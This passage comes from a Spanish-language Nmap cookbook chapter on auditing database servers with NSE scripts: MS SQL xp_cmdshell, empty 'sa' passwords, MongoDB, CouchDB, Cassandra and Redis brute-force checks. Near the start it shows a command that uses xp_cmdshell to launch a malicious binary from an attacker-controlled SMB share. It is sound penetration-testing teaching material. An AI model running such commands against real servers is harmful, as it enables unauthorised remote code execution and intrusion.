Por defecto, `ms-sql-xp-cmdshell` intentará ejecutar el comando `ipconfig /all`, pero puedes especificar uno distinto utilizando el argumento de script `ms-sql-xp-cmdshell.cmd`:

```bash
$ nmap --script-args 'ms-sql-xp- cmdshell.cmd="<command>",mssql.username="<user>",mssql.password=""'
--script ms-sql-xp-cmdshell -p1433 <target>
```

Por ejemplo, podríamos abusar de esta funcionalidad para ejecutar un binario malicioso alojado en una carpeta compartida SMB bajo nuestro control:

```bash
$ nmap --script-args 'ms-sql-xp-cmdshell.cmd="start
\\192.168.1.10\shared\updater.exe",mssql.username=sa,mssql.password=karate'
--script ms-sql-xp-cmdshell -p1433 <target>
```

Si el servidor no tiene habilitado el procedimiento `xp_cmdshell`, deberías ver el siguiente mensaje:

```text
| ms-sql-xp-cmdshell:
|    (Use --script-args=ms-sql-xp-cmdshell.cmd='<CMD>' to change command.)
|     [192.168.1.102\MSSQLSERVER]
|_    Procedure xp_cmdshell disabled. For more information see "Surface Area Configuration" in Books Online.
```

Si no proporcionaste credenciales válidas para la autenticación, se mostrará el siguiente mensaje:

```text
| ms-sql-xp-cmdshell:
|    [192.168.1.102:1433]
|_   ERROR: No login credentials.
```

Recuerda que puedes utilizar este script en combinación con `ms-sql-empty-password` para descubrir automáticamente servidores MS SQL con cuentas de superadministrador con contraseña vacía y `xp_cmdshell` habilitado:

```bash
$ nmap --script ms-sql-xp-cmdshell,ms-sql-empty-password -p1433
<target>
```

## Encontrar cuentas de administrador del sistema con contraseñas vacías en servidores MS SQL

Los auditores de pruebas de penetración a menudo necesitan verificar que ninguna cuenta administrativa tenga una contraseña débil. Con la ayuda de NSE, podemos comprobar fácilmente si una instancia de MS SQL tiene una cuenta de administrador del sistema (`sa`) con contraseña vacía.

Esta receta nos enseña a utilizar Nmap para encontrar servidores MS SQL con una contraseña de administrador del sistema vacía.

### Cómo hacerlo...

Para encontrar servidores MS SQL con una cuenta de superadministrador (`sa`) sin contraseña, abre tu terminal e introduce el siguiente comando de Nmap:

```bash
$ nmap -p1433 --script ms-sql-empty-password -v <target>
```

Si se encuentra una cuenta con contraseña vacía, se incluirá en la sección de salida del script:

```text
PORT STATE SERVICE
1433/tcp open   ms-sql-s
| ms-sql-empty-password:
|     [192.168.1.102:1433]
|_    sa:<empty> => Login Success
```

### Cómo funciona...

Las opciones `-p1433 --script ms-sql-empty-password` hacen que Nmap inicie el script NSE `ms-sql-empty-password` si se detecta un servidor MS SQL ejecutándose en el puerto `1433`.

El script `ms-sql-empty-password` fue enviado por *Patrik Karlsson* y mejorado por *Chris Woodbury*. Intenta conectarse a un servidor MS SQL utilizando el nombre de usuario `sa` (la cuenta de administrador del sistema) y una contraseña vacía. Por desgracia, no es raro que aplicaciones o servicios utilicen esta configuración por defecto. Dado que la cuenta tiene privilegios de sistema, los atacantes podrían abusar de ella para escalar privilegios.

### Hay más...

Si el puerto `445` está abierto, puedes utilizarlo para recuperar información a través de *pipes* SMB. Es obligatorio establecer los argumentos `mssql.instance-name` o `mssql.instance-all`:

```bash
$ nmap -sV --script-args mssql.instance-name=MSSQLSERVER --script ms- sql-empty-password -p445 -v <target>
$ nmap -sV --script-args mssql.instance-all --script ms-sql-empty- password -p445 -v <target>
```

La salida se mostrará de la siguiente manera:

```text
PORT STATE SERVICE   VERSION
445/tcp open    netbios-ssn
Host script results:
| ms-sql-empty-password:
|     [192.168.1.102\MSSQLSERVER]
|_    sa:<empty> => Login Success
```

#### Forzar únicamente los puertos escaneados en scripts de MS SQL

Los scripts NSE `ms-sql-brute`, `ms-sql-config.nse`, `ms-sql-empty-password`, `ms-sql-hasdbaccess.nse`, `ms-sql-info.nse`, `ms-sql-query.nse`, `ms-sql-tables.nse` y `ms-sql-xp-cmdshell.nse` pueden intentar conectarse a puertos que no se incluyeron en tu escaneo. Para limitar a NSE a utilizar únicamente los puertos escaneados, usa el argumento `mssql.scanned-ports-only`:

```bash
$ nmap -p1433 --script-args mssql.scanned-ports-only --script ms-sql-* -v <target>
```

## Obtener información de servidores MS SQL con NTLM habilitado

Los servidores MS SQL con autenticación NTLM revelan información de NetBIOS, DNS y de la versión de compilación (*build*) del sistema operativo. Esta información resulta excelente para realizar un *fingerprinting* preciso de un sistema sin necesidad de autenticación.

Esta receta muestra cómo usar Nmap para extraer información de servidores MS SQL con autenticación NTLM habilitada.

### Cómo hacerlo...

Usa el siguiente comando de Nmap para obtener información de servidores MS SQL con autenticación NTLM:

```bash
$nmap -p1433 --script ms-sql-ntlm-info <target>
```

Los resultados incluirán información de NetBIOS, DNS y la versión de compilación del sistema operativo en la sección de salida del script, tal como se muestra a continuación:

```text
1433/tcp  open ms-sql-s
| ms-sql-ntlm-info:
|     Target_Name: TESTSQL
|     NetBIOS_Domain_Name: TESTSQL
|     NetBIOS_Computer_Name: DB-TEST
|     DNS_Domain_Name: 0xdeadbeefcafe.com
|     DNS_Computer_Name: db-test.0xdeadbeefcafe.com
|     DNS_Tree_Name: 0xdeadbeefcafe.com
|_    Product_Version: 6.1.7420
```

### Cómo funciona...

La opción `-p1433 --script ms-sql-ntlm-info` le indica a Nmap que lance el script `ms-sql-ntlm-info` contra el servidor MS SQL que se ejecuta en el puerto `1433`. Este script fue aportado originalmente por *Justin Cacak* y se creó para extraer información de los objetivos antes de la autenticación.

El script `ms-sql-ntlm-info` funciona enviando una solicitud de autenticación NTLM sobre MS-TDS malformada que provoca que el servidor responda con un mensaje **NT LAN Manager Security Support Provider** (**NTLMSSP**) que revela la información mencionada anteriormente.

### Hay más...

El comportamiento descrito anteriormente puede observarse en otros protocolos que admiten autenticación NTLM, como HTTP, IMAP, SMTP, TELNET, NNTP y POP3. Si alguno de estos protocolos tiene habilitada la autenticación NTLM, revelará la información de NetBIOS, DNS y la versión de compilación del sistema operativo al enviar una solicitud de autenticación con credenciales nulas. Además, existen scripts NSE disponibles que podemos usar rápidamente para obtener información adicional de la red, como `http-ntlm-info`, `smtp-ntlm-info`, `telnet-ntlm-info`, `nntp-ntlm-info` y `pop3-ntlm-info`.

## Obtener información de servidores MongoDB

Es posible extraer información de compilación, como detalles del sistema y el estado del servidor —incluyendo el número de conexiones disponibles, el tiempo de actividad (*uptime*) y el uso de memoria—, de un servicio MongoDB.

Esta receta describe cómo obtener información del servidor desde un servicio MongoDB con Nmap.

### Cómo hacerlo...

Abre tu terminal e introduce el siguiente comando de Nmap:

```bash
$ nmap -p27017 --script mongodb-info <target>
```

La información del servidor MongoDB se incluye en la sección de salida del script:

```text
PORT STATE SERVICE
27017/tcp open  mongodb
| mongodb-info:
|     MongoDB Build info
|     ok = 1
|     bits = 64
|     version = 1.2.2
|     gitVersion = nogitversion
|     sysInfo = Linux crested 2.6.24-27-server #1 SMP Fri Mar 12 01:23:09 UTC 2010 x86_64 BOOST_LIB_VERSION=1_40
|     Server status
|     mem
|     resident = 4
|     virtual = 171
|     supported = true
|     mapped = 0
|     ok = 1
|     globalLock
|     ratio = 3.3333098126169e-05
|     lockTime = 28046
|     totalTime = 841385937
|_    uptime = 842
```

### Cómo funciona...

Las opciones `-p 27017 --script mongodb-info` hacen que Nmap inicie el script NSE `mongodb-info` si se detecta el servicio ejecutándose en el puerto `27017`.

El script `mongodb-info` fue escrito por *Martin Holst Swende*. Devuelve información del servidor que incluye el estado y detalles de compilación, así como el sistema operativo, el número de conexiones disponibles, el *uptime* y el uso de memoria.

### Hay más...

Este script depende de la biblioteca `mongodb`; su documentación y opciones se pueden consultar en <https://nmap.org/nsedoc/lib/mongodb.html>.

## Detectar instancias de MongoDB sin autenticación habilitada

Por defecto, las instancias de MongoDB no tienen habilitado el control de acceso. Los usuarios y roles deben configurarse manualmente, y es necesario habilitar la autenticación para proteger las bases de datos de la instancia. Por ello, es bastante habitual encontrar bases de datos MongoDB expuestas que no requieren autenticación.

Esta receta describe cómo usar Nmap para listar bases de datos en MongoDB.

### Cómo hacerlo...

Para listar bases de datos MongoDB con Nmap, introduce el siguiente comando:

```bash
$ nmap -p27017 --script mongodb-databases <target>
```

Las bases de datos se muestran en la sección de salida del script:

```text
PORT  STATE SERVICE
27017/tcp open  mongodb
|_mongodb-brute: No authentication needed
```

### Cómo funciona...

Lanzamos el script NSE `mongodb-databases` si se detecta un servidor MongoDB ejecutándose en el puerto `27017` (`-p 27017 --script mongodb-databases`). Por defecto, MongoDB no tiene habilitada la autenticación, por lo que si los administradores no han configurado usuarios y roles, las bases de datos serán accesibles para cualquiera.

El script `mongodb-brute` fue enviado por *Patrik Karlsson* y puede utilizarse para realizar ataques de autenticación por fuerza bruta contra instancias de MongoDB. El script también es capaz de detectar instancias que no tienen habilitada la autenticación.

### Hay más...

Este script depende de la biblioteca mongodb; su documentación y opciones se pueden consultar en <https://nmap.org/nsedoc/lib/mongodb.html>.

## Listar bases de datos MongoDB

Una instalación de MongoDB puede almacenar varias bases de datos. Listar bases de datos resulta útil tanto para administradores de sistemas como para auditores de pruebas de penetración, y existe un script NSE para hacerlo fácilmente cuando no tenemos un cliente a mano.

Esta receta describe cómo usar Nmap para listar bases de datos en MongoDB.

### Cómo hacerlo...

Para listar bases de datos MongoDB, introduce el siguiente comando:

```bash
$ nmap -p27017 --script mongodb-databases <target>
```

Las bases de datos se muestran en la sección de salida del script:

```text
PORT STATE SERVICE
27017/tcp open mongodb
| mongodb-databases:
| ok = 1
| databases
| 1
| empty = true
| sizeOnDisk = 1
| name = local
| 0
| empty = true
| sizeOnDisk = 1
| name = admin
| 3
| empty = true
| sizeOnDisk = 1
| name = test
| 2
| empty = true
| sizeOnDisk = 1
| name = nice%20ports%2C
|_ totalSize = 0
```

### Cómo funciona...

El comando anterior lanza el script NSE `mongodb-databases` si se detecta un servidor MongoDB ejecutándose en el puerto `27017` (`-p 27017 --script mongodb-databases`). El script `mongodb-databases` fue enviado por Martin Holst Swende e intenta listar todas las bases de datos de una instalación de MongoDB.

### Hay más...

Este script depende de la biblioteca `mongodb`; su documentación y opciones se pueden consultar en <https://nmap.org/nsedoc/lib/mongodb.html>.

## Listar bases de datos CouchDB

Las instalaciones de **CouchDB** pueden contener varias bases de datos. Nmap ofrece una forma sencilla de listar las bases de datos disponibles para auditores de pruebas de penetración que buscan contenido de interés o para administradores de sistemas que necesitan supervisar la presencia de bases de datos no autorizadas (*rogue*).

Esta receta te mostrará cómo listar bases de datos en servidores CouchDB con Nmap.

### Cómo hacerlo...

Para listar todas las bases de datos en un servidor CouchDB con Nmap, introduce el siguiente comando:

```bash
$nmap -p5984 --script couchdb-databases <target>
```

Los resultados incluirán todas las bases de datos devueltas en la sección de salida del script:

```text
PORT STATE SERVICE VERSION
5984/tcp open   httpd  Apache CouchDB 0.10.0 (ErlangOTP/R13B)
| couchdb-databases:
|     1 = nmap
|_    2 = packtpub
```

### Cómo funciona...

Las opciones `-p5984 --script couchdb-databases` le indican a Nmap que inicie el script NSE `couchdb-databases` si se detecta un servicio HTTP de CouchDB ejecutándose en el puerto `5984`.

El script `couchdb-databases` fue escrito por *Martin Holst Swende* y lista todas las bases de datos disponibles en servicios CouchDB. Consulta el URI `/_all_dbs` y extrae la información de la respuesta devuelta, que tiene el siguiente formato:

```text
["nmap","packtpub"]
```

### Hay más...

Puedes encontrar más información sobre la API utilizada por el servicio HTTP de CouchDB visitando <https://wiki.apache.org/couchdb/HTTP_database_API>.

## Obtener estadísticas de bases de datos CouchDB

Los servidores HTTP de CouchDB pueden devolver estadísticas que resultan invaluables para los administradores de sistemas. Esta información incluye peticiones por segundo, tamaños y otras estadísticas útiles. Por suerte para nosotros, Nmap ofrece una forma sencilla de recuperar esta información.

Esta receta describe cómo obtener estadísticas de bases de datos para el servicio HTTP de CouchDB con Nmap.

### Cómo hacerlo...

Abre tu terminal y ejecuta Nmap con las siguientes opciones:

```bash
$ nmap -p5984 --script couchdb-stats <target>
```

Los resultados se incluirán en la sección de salida del script:

```text
PORT STATE SERVICE
5984/tcp open   httpd
| couchdb-stats:
|     httpd_request_methods
|     PUT (number of HTTP PUT requests)
|     current = 2
|     count = 970
|     GET (number of HTTP GET requests)
current = 52
|     count = 1208
|     couchdb
|     request_time (length of a request inside CouchDB without MochiWeb)
|     current = 1
|     count = 54
|     open_databases (number of open databases)
|     current = 2
|     count = 970
|     open_os_files (number of file descriptors CouchDB has open)
|     current = 2
|     count = 970
|     httpd_status_codes
|     200 (number of HTTP 200 OK responses)
|     current = 27
|     count = 1208
|     201 (number of HTTP 201 Created responses)
|     current = 2
|     count = 970
|     301 (number of HTTP 301 Moved Permanently responses)
|     current = 1
|     count = 269
|     500 (number of HTTP 500 Internal Server Error responses)
|     current = 1
|     count = 274
|     httpd
|     requests (number of HTTP requests)
|     current = 54
|     count = 1208
|_    Authentication : NOT enabled ('admin party')
```

### Cómo funciona...

Las opciones `-p5984 --script couchdb-stats` le indican a Nmap que lance el script NSE `couchdb-stats` si hay un servidor HTTP de CouchDB ejecutándose en el puerto `5984`.

El script `couchdb_stats` fue enviado por *Martin Holst Swende* y únicamente realiza la tarea de recuperar las estadísticas en tiempo de ejecución de un servidor HTTP de CouchDB. Lo hace solicitando el URI `/_stats/` y analizando (*parsing*) los datos serializados que devuelve el servidor:

```json
{"current":1,"count":50,"mean":14.28,"min":0,"max":114,
"stddev":30.40068420 282675,"description":"length of
a request inside CouchDB without MochiWeb"}
```

### Hay más...

Si encuentras una instalación no protegida por autenticación, también deberías inspeccionar los siguientes URIs:

```text
/_utils/
/_utils/status.html
/_utils/config.html
```

Puedes aprender más sobre las estadísticas en tiempo de ejecución de los servidores HTTP de CouchDB en <https://wiki.apache.org/couchdb/Runtime_Statistics>.

## Detectar bases de datos Cassandra sin autenticación habilitada

Por defecto, las bases de datos Cassandra no tienen habilitada la autenticación. Es habitual encontrar bases de datos Apache Cassandra completamente abiertas y accesibles de forma remota debido a que la autenticación y la autorización deben configurarse manualmente.

Esta receta describe cómo usar Nmap para detectar instancias de Apache Cassandra sin autenticación habilitada.

### Cómo hacerlo...

Para detectar bases de datos Apache Cassandra sin autenticación, utiliza el siguiente comando de Nmap:

```bash
$ nmap -p9160 --script cassandra-brute <target>
```

Si la autenticación no está habilitada, se devolverá el siguiente mensaje:

```text
PORT STATE SERVICE
9160/tcp  open  apanil
|_cassandra-brute: Any username and password would do, 'default' was used to test
```

### Cómo funciona...

El script `cassandra-brute` fue escrito para realizar auditorías de contraseñas por fuerza bruta. Dado que Apache Cassandra no tiene habilitada la autenticación por defecto, es habitual encontrar bases de datos expuestas.

El comando anterior lanzó el script NSE `cassandra-brute` si se detecta Cassandra ejecutándose en el puerto `9160` (`-p 9160 --script cassandra-brute`). El script también es capaz de detectar si funciona cualquier combinación de inicio de sesión para autenticarse.

### Hay más...

El script NSE `cassandra-brute` depende de la biblioteca `brute`, que es altamente configurable. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones avanzadas disponibles.

## Auditoría por fuerza bruta de contraseñas en Redis

Redis no admite autenticación por usuario y solo puede protegerse mediante una contraseña. Sin embargo, es habitual encontrarlo expuesto sin contraseña. Como auditores de pruebas de penetración o administradores de sistemas, debemos comprobar si existen contraseñas débiles o ausencia de autenticación cada vez que veamos este servicio.

Esta receta describe cómo realizar una auditoría de contraseñas por fuerza bruta contra Redis con Nmap.

### Cómo hacerlo...

Para realizar una auditoría de contraseñas por fuerza bruta contra Redis, utiliza el siguiente comando de Nmap:

```bash
$ nmap -p6379 --script redis-brute <target>
```

Si la autenticación no está habilitada, se devolverá el siguiente mensaje:

```text
PORT STATE SERVICE
6379/tcp  open  unknown
|_redis-brute: Server does not require authentication
```

### Cómo funciona...

Redis no admite autenticación de usuarios y únicamente puede protegerse con una contraseña si se configura. Pero en escenarios reales habrá muchas instancias sin contraseña. El script `redis-brute` se diseñó para ayudar a realizar auditorías de contraseñas por fuerza bruta contra Redis. El script también es capaz de detectar instancias sin autenticación, por lo que es un script que debes ejecutar siempre que veas Redis en ejecución en el puerto `6379`.

En el comando anterior, lanzamos el script `redis-brute` (`--script redis- brute`) si el puerto `6379` está abierto (`-p6379`). Este comando utilizará la lista predeterminada de nombres de usuario y contraseñas de Nmap. Recuerda que puedes configurar la tuya propia para mejorar la eficacia. No obstante, la lista de contraseñas de Nmap es un buen punto de partida al probar credenciales débiles.

### Hay más...

El script NSE `redis-brute` depende de la biblioteca `brute`, que es altamente configurable. Consulta el *Apéndice B*, *Opciones de auditoría de contraseñas por fuerza bruta*, para conocer más sobre las opciones avanzadas disponibles.

---

[← Capítulo 5](05%20-%20Cap%C3%ADtulo%205%20-%20Escaneo%20de%20servidores%20web.md) | [Índice general](00%20-%20%C3%8Dndice%20general.md) | [Capítulo 7 →](07%20-%20Cap%C3%ADtulo%207%20-%20Escaneo%20de%20servidores%20de%20correo.md)
